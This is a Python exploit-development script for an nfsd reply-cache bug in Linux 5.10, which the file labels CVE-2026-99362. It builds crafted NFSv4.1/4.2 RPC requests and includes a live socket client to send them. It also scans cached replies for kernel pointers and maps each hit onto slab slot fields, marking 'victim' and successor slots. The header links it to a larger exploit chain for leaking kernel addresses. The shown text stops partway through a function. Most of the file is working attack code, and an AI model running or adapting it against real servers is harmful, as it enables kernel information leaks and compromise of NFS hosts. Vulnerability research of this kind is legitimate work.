#!/usr/bin/env python3
"""tf_cached_reply.py -- TF-5 / CVE-2026-99362.

QUESTION
  Can a DRC-cached NFSv4.1 reply (SEQUENCE with cachethis=1) carry a *kernel
  pointer* inside the slot page, i.e. inside slot->sl_data (+0x47) and the
  bytes nfsd4_replay_cache_entry() copies back out of it?

WHY IT MATTERS
  STATUS.md sec.6 route #1: an address source that does not need "page+1".
  If any cachethis=1 reply embeds a pointer, that pointer is *in the slot page*
  by construction (store_cache_entry copies into slot+0x47).

WHAT THIS FILE DOES  (no lab needed for --selftest / --dry-run)
  * models nfsd 5.10's copy geometry straight from the source and reproduces
    all five measured (T -> sl_datalen) points of STATUS.md sec.1.1 without
    fitting anything;
  * builds the candidate wire forms (RPC/COMPOUND, same framing as
    zf_exploit4/chain2: AUTH_UNIX|AUTH_NULL, record marker 0x80000000);
  * scans any blob for canonical kernel pointers (direct map, text, modules,
    vmemmap, cpu_entry_area) and maps each hit to a slot-page offset;
  * replays the identical request to read the cached blob back out of
    slot->sl_data and prints it next to the original reply.

USAGE
  ./tf_cached_reply.py --selftest                 # offline, no sockets
  ./tf_cached_reply.py --dry-run                  # build+hexdump, no sockets
  ./tf_cached_reply.py --host 10.0.0.1 --port 2049 --exec --forms all
  ./tf_cached_reply.py --exec --forms pad,listxattr --prime 40 --json out.json

SOURCE REFERENCES (5.10.0-46-cloud-amd64, /tmp/k510)
  nfs4state.c:3157  base = resp->cstate.data_offset
  nfs4state.c:3158  slot->sl_datalen = buf->len - base
  nfs4state.c:3159  read_bytes_from_xdr_buf(buf, base, slot->sl_data, len)
  nfs4xdr.c:4633    resp->cstate.data_offset = xdr->buf->len   (end of SEQUENCE)
  nfs4xdr.c:5391    nfsd4_encode_operation reserves 8 (opnum+status)
  nfs4xdr.c:5417-5437 truncation only for resource/rep_too_big[_to_cache]
  nfs4xdr.c:4614-4635 nfsd4_encode_sequence: 16+20 = 36 B body
  nfs4proc.c:2581-2590 resp->xdr = &rqstp->rq_res_stream; status+tag+opcnt
  nfs4xdr.c:5543-5546 memcpy(tag) then p += XDR_QUADLEN(taglen)  <-- pad hole
  nfs4xdr.c:5127-5216 nfsd4_encode_listxattrs  12 reserved B (5153), never
                    written on the nfserr_toosmall path (5182-5183, 5215)
  nfs4xdr.c:5019-5050 nfsd4_vbuf_to_stream     <=3 pad B unfilled (fast path)
  svc.c:1503        resv->iov_base = page_address(rq->rq_respages[0])  (no zeroing)
  svc.c:602-609     rq_pages allocated once per svc_rqst (per nfsd thread)
"""

import argparse
import json
import os
import socket
import struct
import sys
import time

# ---------------------------------------------------------------------------
# Constants established from the source (see the header references)
# ---------------------------------------------------------------------------
MAXRESP_CACHED_DEFAULT = 100      # the measured lab session (STATUS.md sec.1.1)
SLOT_STRIDE = 0x60                # kmalloc-96
SL_DATA = 0x47                    # struct nfsd4_slot.sl_data
SL_CRED = 0x08

HDR = 24          # xid, REPLY, ACCEPT, verf flavor, verf len, accept_stat
OFF_STATUS = 24   # COMPOUND4res.status
OFF_TAGLEN = 28
OFF_TAG = 32
SEQ_BODY = 36     # nfsd4_encode_sequence: 16 sid + 5 words
OP_HDR = 8        # opnum + status

NFSD4_MAX_TAGLEN = 128           # nfsd.ko: cmp $0x80 after decoding taglen
HDRSEQ = 36                      # 24 + status + taglen + opcnt
BEFORE_SEQ = 80                  # 24+4+4+tag+4 opcnt+8 op hdr+36 seq body

# NFSv4.1/4.2 opcodes (RFC 5661/8276; nfsd4_enc_ops has 76 slots -> max 75)
OP_GETATTR = 9
OP_GETFH = 10
OP_LOOKUP = 15
OP_OPEN = 18
OP_PUTFH = 22
OP_PUTROOTFH = 24
OP_READDIR = 26
OP_SECINFO = 33
OP_EXCHANGE_ID = 42
OP_CREATE_SESSION = 43
OP_DESTROY_SESSION = 44
OP_SEQUENCE = 53
OP_RECLAIM_COMPLETE = 58
OP_GETXATTR = 72
OP_SETXATTR = 73
OP_LISTXATTRS = 74

AUTH_NULL, AUTH_UNIX = 0, 1

# pointer classes (x86-64 5-level/4-level, 5.10 Debian cloud)
PTR_CLASSES = (
    (0xFFFF888000000000, 0xFFFFC88000000000, "direct-map",
     "physmap: 0xffff8xxx/0xffff9xxx object (slab page, task, dentry...)"),
    (0xFFFFFFFF80000000, 0xFFFFFFFFC0000000, "text",
     "kernel text/rodata/data: 0xffffffff8xxxxxxx"),
    (0xFFFFFFFFC0000000, 0xFFFFFFFFD0000000, "module", "module range"),
    (0xFFFFEA0000000000, 0xFFFFEB0000000000, "vmemmap", "struct page array"),
    (0xFFFFFE0000000000, 0xFFFFFF0000000000, "cpu_entry_area",
     "CPU entry area / vmalloc (0xfffffe0000000008 = a GROUP_INFO bait)"),
)


def p32(x):
    return struct.pack(">I", x & 0xFFFFFFFF)


def p64(x):
    return struct.pack(">Q", x & 0xFFFFFFFFFFFFFFFF)


def pad4(n):
    return (4 - n % 4) % 4


def align4(n):
    return (n + 3) & ~3


def opaque(b):
    return p32(len(b)) + b + b"\x00" * pad4(len(b))


def d32(b, o):
    if b is None or o < 0 or o + 4 > len(b):
        return None
    return struct.unpack_from(">I", b, o)[0]


def q64le(b, o):
    if o < 0 or o + 8 > len(b):
        return None
    return struct.unpack_from("<Q", b, o)[0]


# ---------------------------------------------------------------------------
# RPC / COMPOUND wire builders  (identical framing to chain2.rpc/compound)
# ---------------------------------------------------------------------------
def cred_null():
    return p32(AUTH_NULL) + p32(0)


def cred_unix(uid=0, gid=0, gids=(), host=b"tf5"):
    body = (p32(0) + opaque(host) + p32(uid) + p32(gid) + p32(len(gids))
            + b"".join(p32(g) for g in gids))
    return p32(AUTH_UNIX) + p32(len(body)) + body


def rpc(xid, body, cred=None):
    c = cred if cred is not None else cred_null()
    return (p32(xid) + p32(0) + p32(2) + p32(100003) + p32(4) + p32(1)
            + c + p32(0) + p32(0) + body)


def compound(tag, ops, minorversion=1):
    return opaque(tag) + p32(minorversion) + p32(len(ops)) + b"".join(ops)


def op_sequence(sid, seqid, slot, cachethis, maxslots=0):
    return (p32(OP_SEQUENCE) + sid + p32(seqid) + p32(slot) + p32(maxslots)
            + p32(cachethis))


def op_putfh(fh):
    return p32(OP_PUTFH) + opaque(fh)


def op_putrootfh():
    return p32(OP_PUTROOTFH)


def op_getfh():
    return p32(OP_GETFH)


def op_lookup(name):
    return p32(OP_LOOKUP) + opaque(name)


def op_getattr(bmval):
    words = [w & 0xFFFFFFFF for w in bmval]
    while len(words) < 3:
        words.append(0)
    n = 3
    while n and words[n - 1] == 0:
        n -= 1
    return p32(OP_GETATTR) + p32(n) + b"".join(p32(w) for w in words[:n])


def op_readdir(fh, cookie=0, verf=b"\x00" * 8, dircount=512, maxcount=2048,
               bmval=(0x00000001, 0, 0)):
    words = list(bmval) + [0, 0]
    n = 3
    while n and words[n - 1] == 0:
        n -= 1
    return (p32(OP_READDIR) + opaque(fh) + p64(cookie) + verf
            + p32(dircount) + p32(maxcount) + p32(n)
            + b"".join(p32(w) for w in words[:n]))


def op_listxattrs(cookie=0, maxcount=8):
    return p32(OP_LISTXATTRS) + p64(cookie) + p32(maxcount)


def op_getxattr(name, maxcount=4096):
    return p32(OP_GETXATTR) + opaque(name) + p32(maxcount)


def op_setxattr(name, value, flags=0):
    return (p32(OP_SETXATTR) + opaque(name) + opaque(value) + p32(flags))


def op_exchange_id(owner=b"tf5", verf=None):
    verf = verf if verf is not None else os.urandom(8)
    return (p32(OP_EXCHANGE_ID) + verf + opaque(owner)
            + p32(0) + p32(0) + p32(0))


def op_create_session(clid, seq, cached, slots, maxops=16):
    def chan(c, s):
        return (p32(0) + p32(1048576) + p32(1048576) + p32(c) + p32(maxops)
                + p32(s) + p32(0))
    return (p32(OP_CREATE_SESSION) + p64(clid) + p32(seq) + p32(0)
            + chan(cached, slots) + chan(0, 1) + p32(0) + p32(1) + p32(0))


def op_reclaim_complete():
    return p32(OP_RECLAIM_COMPLETE) + p32(0)


def op_destroy_session(sid):
    return p32(OP_DESTROY_SESSION) + sid


# ---------------------------------------------------------------------------
# Reply geometry model (derived from nfs4state.c/nfs4xdr.c, not fitted)
# ---------------------------------------------------------------------------
def model(taglen, maxresp_cached, slack=0, nops=1, cachethis=True):
    """Predict the cached copy length and every field offset.

    hdr      = 24 RPC + 4 status + 4 taglen + A tag + 4 opcnt   = 36 + A
    restrict C = maxresp_cached - rq_auth_slack

      C <  hdr            -> xdr_restrict_buflen() fails, nfsd4_sequence returns
                             an error, cstate->slot is never set -> NO store.
      C <  hdr + 8        -> the 8-byte SEQUENCE op header cannot be reserved
                             (nfs4xdr.c:5391) -> reply is hdr, dl = hdr.
      C <  hdr + 8 + 36   -> encode_sequence() reserve fails; data_offset stays
                             0; truncate to post_err_offset -> dl = hdr + 8.
      else                -> SEQUENCE encodes, data_offset = hdr + 8 + 36,
                             dl = buf->len - data_offset (0 for a solo SEQ).
    """
    A = align4(taglen)
    hdr = HDRSEQ + A
    # nfs4state.c:4041 buflen = cachethis ? maxresp_cached : maxresp_sz
    C = (maxresp_cached if cachethis else 0x100000) - slack
    m = {
        "taglen": taglen, "aligned": A, "maxresp_cached": maxresp_cached,
        "cachethis": cachethis, "C": C, "hdr": hdr,
        "pad_off": OFF_TAG + taglen, "pad_len": A - taglen,
        "opcnt_off": OFF_TAG + A, "opnum_off": OFF_TAG + A + 4,
        "opstat_off": OFF_TAG + A + 8,
        "data_offset": None, "dl": 0, "store": False, "state": "",
        "status_hint": None,
    }
    if C < hdr:
        m.update(state="no-restrict-no-store", store=False, dl=0,
                 reply_len=hdr + OP_HDR, status_hint="rep_too_big_to_cache")
        return m
    if C < hdr + OP_HDR:
        m.update(state="no-op-header", store=True, dl=hdr, reply_len=hdr)
        return m
    if C < hdr + OP_HDR + SEQ_BODY:
        m.update(state="seq-encode-fails", store=True, dl=hdr + OP_HDR,
                 reply_len=hdr + OP_HDR, data_offset=0)
        return m
    do = hdr + OP_HDR + SEQ_BODY
    m.update(state="sequence-ok", store=True, data_offset=do, dl=0,
             reply_len=do, status_hint=None)
    return m


MEASURED_LAW = [  # (taglen, maxresp_cached, sl_datalen) -- STATUS.md sec.1.1
    (0, 100, 0), (20, 100, 0), (21, 100, 68), (42, 100, 88), (64, 100, 100),
]


# ---------------------------------------------------------------------------
# blob scanner
# ---------------------------------------------------------------------------
def classify(v):
    for lo, hi, name, note in PTR_CLASSES:
        if lo <= v < hi:
            return name, note
    return None, None


def scan_blob(blob, base_is_slot_data=True, near=False):
    """Return (hits, suspicious).

    hits: any offset whose little-endian u64 lands in a canonical kernel range
    (these are the only values worth acting on).  suspicious: only with
    near=True, 8-byte-aligned words with a 0xffff prefix outside the known
    classes -- noisy by construction, useful when nothing else fires."""
    hits, aligned_keys = [], set()
    for off in range(0, len(blob) - 7):
        v = struct.unpack_from("<Q", blob, off)[0]
        name, note = classify(v)
        if name is None:
            continue
        if off % 8 == 0:
            aligned_keys.add(off)
        hits.append({
            "off": off, "value": v, "class": name, "note": note,
            "aligned": off % 8 == 0,
            "slot_off": (SL_DATA + off) if base_is_slot_data else None,
            "slot_field": slot_field(off) if base_is_slot_data else None,
        })
    suspicious = []
    if near:
        for off in range(0, (len(blob) - 7) // 8 * 8 + 1, 8):
            v = struct.unpack_from("<Q", blob, off)[0]
            if (v >> 48) == 0xFFFF and classify(v) == (None, None):
                suspicious.append({"off": off, "value": v,
                                   "why": "0xffff-prefixed, outside known "
                                          "classes"})
    return hits, suspicious


def slot_field(off):
    """blob byte `off` is at slot+0x47+off; name the field it lands on."""
    rel = SL_DATA + off
    names = {
        0x00: "sl_seqid", 0x04: "sl_status", 0x08: "sl_cred.cr_uid",
        0x0c: "sl_cred.cr_gid", 0x10: "sl_cred.cr_group_info",
        0x18: "sl_cred.cr_flavor", 0x20: "sl_cred.cr_raw_principal",
        0x28: "sl_cred.cr_principal", 0x30: "sl_cred.cr_targ_princ",
        0x38: "sl_cred.cr_gss_mech", 0x40: "sl_datalen", 0x44: "sl_opcnt",
        0x46: "sl_flags", 0x47: "sl_data[0]",
    }
    slot, in_slot = divmod(rel, SLOT_STRIDE)
    tag = "victim" if slot == 0 else "succ+%d" % slot
    return "%s+%#04x %s" % (tag, in_slot,
                            names.get(in_slot, "sl_data[%d]" % in_slot))


def hexdump(b, width=16, limit=None):
    out = []
    n = len(b) if limit is None else min(limit, len(b))
    for o in range(0, n, width):
        chunk = b[o:o + width]
        hx = " ".join("%02x" % c for c in chunk)
        asc = "".join(chr(c) if 32 <= c < 127 else "." for c in chunk)
        out.append("%04x  %-*s  %s" % (o, width * 3 - 1, hx, asc))
    if n < len(b):
        out.append("... (%d more bytes)" % (len(b) - n))
    return "\n".join(out)


# ---------------------------------------------------------------------------
# forms
# ---------------------------------------------------------------------------
PUTFH_REPLY = 8   # opnum + status; a PUTFH reply body is empty


def putfh_len(fh):
    """request-side length of OP_PUTFH (4 + opaque fh)."""
    return 4 + 4 + len(fh) + pad4(len(fh))


def build_forms(ctx):
    """ctx: dict(tag_marker, xattr_name, xattr_value, supported)."""
    f = {}

    # ---- bug path (data_offset == 0) -------------------------------------
    f["min"] = {  # reference: the 21-byte discovery mark shape
        "why": "measured store shape (STATUS 1.1): T=21 -> dl=68",
        "mv": 1, "mrc": 100, "tag": bytes(21), "needs": [],
        "tail": lambda c: [],
        "expect": model(21, 100),
    }
    f["max"] = {  # largest copy the bug path can produce at maxresp_cached=100
        "why": "T=64 -> dl=100 (the two-store arm's first store)",
        "mv": 1, "mrc": 100, "tag": bytes(64), "needs": [],
        "tail": lambda c: [],
        "expect": model(64, 100),
    }
    f["pad"] = {  # tag padding hole: reply[93..96) is never written
        "why": "T=61 -> A=64, dl=100, pad=reply[93..96) = stale reply-page bytes",
        "mv": 1, "mrc": 100, "tag": bytes(61), "needs": [],
        "tail": lambda c: [],
        "expect": model(61, 100),
    }
    f["bound"] = {  # NFSD4_MAX_TAGLEN=128 and the no-store boundary at C=100
        "why": "C < 36+A -> nfsd4_sequence errors before the slot is set: no store",
        "mv": 1, "mrc": 100, "tag": bytes(128), "needs": [],
        "tail": lambda c: [],
        "expect": model(128, 100),
    }

    # ---- normal path (data_offset == 80+A): op bodies get cached ---------
    f["getfh"] = {  # STATUS sec.6's untested hypothesis, minimal form
        "why": "blob = GETFH encoding (opaque fh) - the stateid/handle test",
        "mv": 1, "mrc": 4096, "tag": bytes(0), "needs": ["fh"],
        "tail": lambda c: [op_putfh(c["fh"]), op_getfh()],
        "expect": model(0, 4096),
    }
    f["getattr"] = {  # the attribute sweep (FILEHANDLE/FSID/MOUNTED_ON_FILEID..)
        "why": "blob = GETATTR encoding of every attribute the server supports",
        "mv": 1, "mrc": 4096, "tag": bytes(0), "needs": ["fh"],
        "tail": lambda c: [op_putfh(c["fh"]), op_getattr(c["bmval"])],
        "expect": model(0, 4096),
    }
    f["readdir"] = {  # READDIR: fileid/cookie/verifier + entry attrs
        "why": "blob = READDIR encoding (entry cookies + fattr4)",
        "mv": 1, "mrc": 4096, "tag": bytes(0), "needs": ["fh"],
        "tail": lambda c: [op_putfh(c["fh"]),
                           op_readdir(c["fh"], bmval=(0x180002, 0, 0))],
        "expect": model(0, 4096),
    }
    f["getxattr"] = {  # <=3 stale bytes after a non-4-aligned value
        "why": "nfsd4_vbuf_to_stream() fast path never zeroes the xdr pad",
        "mv": 2, "mrc": 512, "tag": bytes(0), "needs": ["fh", "xattr"],
        "tail": lambda c: [op_putfh(c["fh"]),
                           op_getxattr(c["xattr_name"], 4096)],
        # nfsd4_vbuf_to_stream() fast path: the <=3 XDR pad bytes after a
        # value that fits the head buffer are never written (nfs4xdr.c:5026)
        "hole": lambda c: (PUTFH_REPLY + OP_HDR + 4 + len(c["xattr_value"]),
                           pad4(len(c["xattr_value"]))),
        "expect": model(0, 512),
    }
    f["listxattr"] = {  # 12 reserved bytes, never written on the error path
        "why": "LISTXATTRS toosmall path: reply keeps 12 stale reply-page bytes",
        "mv": 2, "mrc": 512, "tag": bytes(0), "needs": ["fh", "xattr"],
        "tail": lambda c: [op_putfh(c["fh"]), op_listxattrs(0, 8)],
        # 12 B reserved for (cookie, count) and only written on the success
        # path; nfserr_toosmall is not in the truncate list (nfs4xdr.c:5425)
        "hole": lambda c: (PUTFH_REPLY + OP_HDR, 12),
        "expect": model(0, 512),
    }
    return f


# ---------------------------------------------------------------------------
# offline self-test
# ---------------------------------------------------------------------------
def selftest():
    ok, bad = 0, []

    def ck(cond, msg):
        nonlocal ok
        if cond:
            ok += 1
        else:
            bad.append(msg)

    # 1. the copy-length law reproduces every measured point
    for t, mrc, want in MEASURED_LAW:
        m = model(t, mrc)
        ck(m["dl"] == want,
           "law T=%d mrc=%d -> dl=%s want %s (%s)" % (t, mrc, m["dl"], want,
                                                      m["state"]))
    ck(model(128, 4096)["state"] == "sequence-ok",
       "T=128 with a big maxresp_cached must take the normal path")
    ck(model(128, 100)["store"] is False,
       "T=128 at C=100 must not reach the store path at all")
    ck(model(57, 100)["dl"] == 96
       and model(57, 100)["state"] == "no-op-header",
       "T=57 -> 36+align4(57)=96 copy, no room for the 8-byte op header")

    # 2. field offsets are self-consistent for every tag length
    for t in range(0, NFSD4_MAX_TAGLEN + 1):
        m = model(t, 100)
        ck(m["opcnt_off"] == OFF_TAG + align4(t), "opcnt offset T=%d" % t)
        ck(m["opnum_off"] == m["opcnt_off"] + 4, "opnum offset T=%d" % t)
        if m["data_offset"]:
            ck(m["data_offset"] == m["opnum_off"] + OP_HDR + SEQ_BODY,
               "data_offset T=%d" % t)
        if m["state"] in ("seq-encode-fails", "no-op-header"):
            ck(HDRSEQ + align4(t) == m["hdr"], "hdr T=%d" % t)

    # 3. builders: round-trip the compound we build
    sid = bytes(range(16))
    body = compound(b"abcd", [op_sequence(sid, 7, 2, 1), op_putrootfh(),
                              op_getfh()], minorversion=1)
    ck(d32(body, 0) == 4 and body[4:8] == b"abcd", "tag encode")
    o = 4 + 4
    ck(d32(body, o) == 1 and d32(body, o + 4) == 3, "minorversion/opcnt")
    o += 8
    ck(d32(body, o) == OP_SEQUENCE, "first op = SEQUENCE")
    ck(body[o + 4:o + 20] == sid, "sessionid")
    ck(d32(body, o + 20) == 7 and d32(body, o + 24) == 2, "seqid/slotid")
    ck(d32(body, o + 32) == 1, "cachethis")
    o += 36
    ck(d32(body, o) == OP_PUTROOTFH, "op2")
    ck(d32(body, o + 4) == OP_GETFH, "op3")
    req = rpc(0x11223344, body, cred_unix(0, 0))
    ck(d32(req, 0) == 0x11223344 and d32(req, 4) == 0, "rpc xid/CALL")
    ck(d32(req, 8) == 2 and d32(req, 12) == 100003 and d32(req, 16) == 4,
       "rpc prog/vers")
    ck(d32(req, 24) == AUTH_UNIX, "cred flavor")
    credlen = d32(req, 28)
    tag_off = 24 + 8 + credlen + 8          # cred, verf flavor+len, verf body
    ck(credlen % 4 == 0 and tag_off == 40 + credlen, "cred length")
    ck(d32(req, tag_off) == 4, "taglen position")
    ck(len(req) == tag_off + len(body), "rpc length accounting")

    # 4. attribute / readdir / xattr request encodings
    g = op_getattr((0x00000001, 0, 0))
    ck(d32(g, 0) == OP_GETATTR and d32(g, 4) == 1 and d32(g, 8) == 1,
       "getattr(supported_attrs) encode")
    g3 = op_getattr((0xFFFFFFFF, 0xFFFFFFFF, 0x3))
    ck(d32(g3, 4) == 3 and len(g3) == 20, "getattr 3-word bitmap")
    rd = op_readdir(b"\x00" * 8)
    ck(d32(rd, 0) == OP_READDIR and d32(rd, 4) == 8, "readdir encode")
    lx = op_listxattrs(0, 8)
    ck(d32(lx, 0) == OP_LISTXATTRS and d32(lx, 12) == 8, "listxattrs encode")
    gx = op_getxattr(b"user.a", 4096)
    ck(d32(gx, 0) == OP_GETXATTR and d32(gx, 4) == 6, "getxattr encode")

    # 5. session / exchange / create_session
    cs = op_create_session(0x1122334455667788, 1, 512, 4)
    ck(d32(cs, 0) == OP_CREATE_SESSION, "create_session op")
    ck(struct.unpack_from(">Q", cs, 4)[0] == 0x1122334455667788, "clientid")
    ck(d32(cs, 4 + 8 + 4 + 4 + 12) == 512, "ca_maxresp_cached position")

    # 6. every form builds and matches its model
    ctx = {"fh": b"\x01\x02\x03\x04", "xattr": True,
           "xattr_name": b"user.tf5mark", "bmval": (0x00000001, 0, 0),
           "tag_marker": b"\xa5" * 100}
    forms = build_forms(ctx)
    for name, spec in forms.items():
        tag = spec["tag"]
        ck(len(tag) <= NFSD4_MAX_TAGLEN, "%s: tag within NFSD4_MAX_TAGLEN" % name)
        ops = [op_sequence(b"\x00" * 16, 1, 1, 1)] + spec["tail"](ctx)
        c = compound(tag, ops, spec["mv"])
        r = rpc(1, c, cred_null())
        m = spec["expect"]
        ck(d32(r, 0) == 1 and d32(r, 12) == 100003, "%s: rpc header" % name)
        if m["state"] == "sequence-ok":
            ck(m["dl"] == 0, "%s: solo/op-body blob" % name)
        # the reply model must name a blob start for the normal path
        if m["data_offset"]:
            ck(m["data_offset"] == BEFORE_SEQ + align4(len(tag)),
               "%s: data_offset" % name)

    # 6b. unwritten-byte holes: offsets must be inside the blob after PUTFH
    fh = ctx["fh"]
    ck(forms["listxattr"]["hole"](ctx) == (16, 12),
       "listxattrs 12-byte hole at blob offset 16")
    ctx3 = dict(ctx, xattr_value=b"tf5")
    ck(forms["getxattr"]["hole"](ctx3) == (20 + 3, 1),
       "getxattr 1-byte pad hole right after the value")
    ctx4 = dict(ctx, xattr_value=b"abcd")
    ck(forms["getxattr"]["hole"](ctx4)[1] == 0, "aligned value: no pad hole")

    # 7. scanner: canonical hits, near misses, unaligned
    buf = bytearray(0x140)
    struct.pack_into("<Q", buf, 40, 0xFFFF888012345678)
    struct.pack_into("<Q", buf, 96, 0xFFFFFFFF81ABCDEF)
    struct.pack_into("<Q", buf, 128, 0xFFFFFE0000000008)
    struct.pack_into("<Q", buf, 160, 0xFFFF7FFF00000000)     # not canonical
    struct.pack_into("<Q", buf, 168, 0x0000FFFF88800000)     # truncated
    struct.pack_into("<Q", buf, 201, 0xFFFF900000001000)     # unaligned
    hits, susp = scan_blob(bytes(buf))
    offs = {h["off"]: h for h in hits}
    ck(40 in offs and offs[40]["class"] == "direct-map", "hit direct map")
    ck(96 in offs and offs[96]["class"] == "text", "hit text")
    ck(128 in offs and offs[128]["class"] == "cpu_entry_area", "hit CEA")
    ck(160 not in offs, "reject 0xffff7fff...")
    ck(168 not in offs, "reject 0x0000ffff...")
    ck(201 in offs and offs[201]["aligned"] is False, "hit unaligned")
    ck(offs[40]["slot_off"] == SL_DATA + 40, "slot mapping")
    ck(scan_blob(b"\x00\x00\x00\x03" + b"\xff" * 4, near=False)[1] == [],
       "near-miss list empty by default")
    ck("succ+1" in offs[96]["slot_field"], "successor slot naming")

    # 8. hexdump smoke
    ck(hexdump(b"\x00" * 33).count("\n") == 2, "hexdump rows")

    print("selftest: %d checks passed, %d failed" % (ok, len(bad)))
    for b in bad[:20]:
        print("  FAIL", b)
    return not bad


# ---------------------------------------------------------------------------
# dry run: build everything, print, touch no socket
# ---------------------------------------------------------------------------
def dry_run(args):
    ctx = {"fh": bytes.fromhex("0102030405060708"),
           "xattr": True, "xattr_name": b"user.tf5mark",
           "bmval": (0x00000001, 0, 0), "tag_marker": b"\xa5" * 100}
    forms = build_forms(ctx)
    total = 0
    for name in (args.forms.split(",") if args.forms != "all" else forms):
        spec = forms[name]
        tag = spec["tag"]
        m = spec["expect"]
        ops = [op_sequence(b"\x00" * 16, 1, 1, 1)] + spec["tail"](ctx)
        req = rpc(0x60000001, compound(tag, ops, spec["mv"]), cred_null())
        total += len(req)
        print("=" * 78)
        print("%-9s mv=%d maxresp_cached=%d taglen=%d  %s"
              % (name, spec["mv"], spec["mrc"], len(tag), spec["why"]))
        print("  model: state=%s dl=%s data_offset=%s reply_len=%s pad=[%d,%d)"
              % (m["state"], m["dl"], m["data_offset"], m["reply_len"],
                 m["pad_off"], m["pad_off"] + m["pad_len"]))
        if m["data_offset"]:
            print("  blob starts at reply offset %d (== DATA_OFFSET); replay "
                  "prefix 80+align4(T) = %d" % (m["data_offset"],
                                                m["data_offset"]))
        print("  request: %d bytes (rpc %d + compound %d)"
              % (len(req), len(req) - len(compound(tag, ops, spec["mv"])),
                 len(compound(tag, ops, spec["mv"]))))
        print(hexdump(req, 16, 96))
    print("=" * 78)
    print("dry-run: %d form(s), %d bytes of requests, no socket opened"
          % (len(forms), total))
    return 0


# ---------------------------------------------------------------------------
# minimal NFSv4.1/4.2 client
# ---------------------------------------------------------------------------
class Abort(Exception):
    pass


class Transport:
    def __init__(self, host, port, timeout=25.0):
        self.s = socket.create_connection((host, port), timeout=10.0)
        self.s.settimeout(timeout)
        self.xid = 0x60000000 + (os.getpid() & 0xFFF) * 8
        self.rpc = 0

    def call(self, body, cred=None):
        self.xid = (self.xid + 1) & 0x7FFFFFFF
        msg = rpc(self.xid, body, cred)
        self.s.sendall(p32(0x80000000 | len(msg)) + msg)
        self.rpc += 1
        return self.recv()

    def recv(self):
        data, last = b"", False
        while not last:
            h = self.s.recv(4)
            if len(h) < 4:
                raise Abort("short record header")
            n = struct.unpack(">I", h)[0]
            last, n = bool(n & 0x80000000), n & 0x7FFFFFFF
            part = b""
            while len(part) < n:
                got = self.s.recv(n - len(part))
                if not got:
                    raise Abort("short record body")
                part += got
            data += part
        if len(data) < 24 or data[4:8] != p32(1) or data[8:12] != p32(0):
            return {"full": data, "accept": None, "status": None, "body": b""}
        off = 20 + align4(d32(data, 16))
        accept = d32(data, off)
        if accept != 0:
            return {"full": data, "accept": accept, "status": None,
                    "body": b""}
        return {"full": data, "accept": 0, "status": d32(data, off + 4),
                "body": data[off + 4:]}

    def close(self):
        try:
            self.s.close()
        except OSError:
            pass


def walk_ops(body):
    """(status, [(opnum, op_status, offset_of_body)]) for the ops we emit."""
    if not body or len(body) < 12:
        return None, []
    off, tl = 4, d32(body, 4)
    off += 4 + tl + pad4(tl)
    n = d32(body, off)
    off += 4
    ops = []
    for _ in range(n or 0):
        if off + 8 > len(body):
            break
        opn, ost = d32(body, off), d32(body, off + 4)
        off += 8
        ops.append((opn, ost, off))
        if ost:
            break
        if opn == OP_SEQUENCE:
            off += SEQ_BODY
        elif opn == OP_GETFH:
            ln = d32(body, off)
            off += 4 + ln + pad4(ln)
        elif opn in (OP_PUTFH, OP_PUTROOTFH, OP_LOOKUP, 16, 31, 32, 30):
            pass          # empty reply body: PUTFH/PUTROOTFH/LOOKUP/LOOKUPP
                          # SAVEFH/RESTOREFH/RENEW
        else:
            break
    return d32(body, 0), ops


class Client:
    def __init__(self, args):
        self.args = args
        self.t = Transport(args.host, args.port, args.timeout)
        self.cid = None
        self.csseq = 0
        self.seq = 0
        self.forms = {}

    # -- session bootstrap ---------------------------------------------------
    def exchange_id(self):
        st, body, *_ = self.call([op_exchange_id(b"tf5-" + os.urandom(3).hex()
                                                 .encode())], mv=1)
        _s, ops = walk_ops(body)
        if not ops or ops[0][1]:
            raise Abort("EXCHANGE_ID failed: %s/%s"
                        % (st, ops and ops[0][1]))
        self.cid = struct.unpack_from(">Q", body, ops[0][2])[0]
        return self.cid

    def call(self, ops, mv=1, tag=b"", cred=None):
        r = self.t.call(compound(tag, ops, mv), cred)
        return r["status"], r["body"], r["full"]

    def create_session(self, cached, slots, mv=1):
        if self.cid is None:
            self.exchange_id()
        self.csseq += 1
        st, body, *_ = self.call([op_create_session(self.cid, self.csseq,
                                                    cached, slots)], mv=mv)
        _s, ops = walk_ops(body)
        if not ops or ops[0][1]:
            raise Abort("CREATE_SESSION(cached=%d,slots=%d) failed %s/%s"
                        % (cached, slots, st, ops and ops[0][1]))
        o = ops[0][2]
        return body[o:o + 16]

    # -- helpers -------------------------------------------------------------
    def root_fh(self, carrier):
        self.seq += 1
        st, body, *_ = self.call([op_sequence(carrier, self.seq, 0, 0),
                                  op_putrootfh()] + self._walk_export() +
                                 [op_getfh()], cred=cred_unix(0, 0))
        _s, ops = walk_ops(body)
        for n, s, o in ops:
            if n == OP_GETFH and not s:
                ln = d32(body, o)
                return body[o + 4:o + 4 + ln]
        raise Abort("GETFH(root) failed (%s)" % (ops and ops[-1][1],))

    def _walk_export(self):
        raw = self.args.export.replace(",", "/")
        return [op_lookup(x.encode()) for x in raw.split("/") if x]

    def supported_attrs(self, carrier, fh):
        self.seq += 1
        st, body, *_ = self.call([op_sequence(carrier, self.seq, 0, 0),
                                  op_putfh(fh), op_getattr((1, 0, 0))],
                                 cred=cred_unix(0, 0))
        _s, ops = walk_ops(body)
        o = None
        for n, s, ob in ops:
            if n == OP_GETATTR and not s:
                o = ob
        if o is None:
            return None
        n = d32(body, o) or 0                       # echoed bitmap length
        o += 4 + 4 * n
        if o + 4 > len(body):
            return None
        c = d32(body, o) or 0                       # supported_attrs bitmap
        words = [d32(body, o + 4 + 4 * i) or 0 for i in range(min(c, 3))]
        while len(words) < 3:
            words.append(0)
        return tuple(words)

    def ensure_xattr(self, carrier, fh):
        """SETXATTR is an NFSv4.2 op: use a dedicated 4.2 session."""
        car = self.create_session(MAXRESP_CACHED_DEFAULT, 4, mv=2)
        self.seq += 1
        st, body, *_ = self.call([op_sequence(car, self.seq, 0, 0),
                                  op_putfh(fh),
                                  op_setxattr(self.args.xattr_name,
                                              self.args.xattr_value)],
                                 mv=2, cred=cred_unix(0, 0))
        _s, ops = walk_ops(body)
        st2 = next((s2 for n2, s2, _o in ops if n2 == OP_SETXATTR), None)
        self.last_setxattr = st2
        return st2 in (0, 10002)   # ok / already exists; 10009 notsupp means skip


# ---------------------------------------------------------------------------
# one experiment
# ---------------------------------------------------------------------------
def run_form(cl, name, spec, ctx, args):
    rep = {"form": name, "why": spec["why"], "mv": spec["mv"],
           "maxresp_cached": spec["mrc"], "taglen": len(spec["tag"]),
           "model": spec["expect"]}
